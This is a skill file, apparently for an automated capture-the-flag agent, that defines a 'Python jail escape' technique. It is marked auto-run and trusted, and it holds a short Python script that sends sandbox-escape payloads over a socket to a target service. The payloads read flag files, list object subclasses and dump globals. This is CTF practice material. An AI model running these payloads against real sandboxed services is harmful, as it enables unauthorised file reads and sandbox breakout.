---
id: gap-misc-pyjail
name: Python jail escape
description: Send common PyJail escape payloads to a Python sandbox service.
category: misc
triggers: [pyjail, python jail, sandbox, restricted python]
tools: [python3, nc]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [misc-category-overview, challenge-macos-pid-reuse-9a4cbb]
references: [skill:misc-category-overview, skill:challenge-macos-pid-reuse-9a4cbb]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Python jail

Target should be `host:port` for the jail service.

## Steps

### 1. Send escape payloads

```python
import socket

target = "{target}".replace("http://", "").replace("https://", "")
host, _, port = target.partition(":")
port = int(port or 1337)
payloads = [
    "print(open('flag').read())",
    "print(open('/flag').read())",
    "print(().__class__.__bases__[0].__subclasses__())",
    "print(globals())",
]
for payload in payloads:
    try:
        with socket.create_connection((host, port), timeout=8) as sock:
            sock.sendall((payload + "\n").encode())
            print("==", payload)
            print(sock.recv(8192).decode("utf-8", "replace")[:2000])
    except Exception as exc:
        print("failed", payload, exc)
```

## Expected

The jail evaluates an escape payload and returns the flag or a usable object.
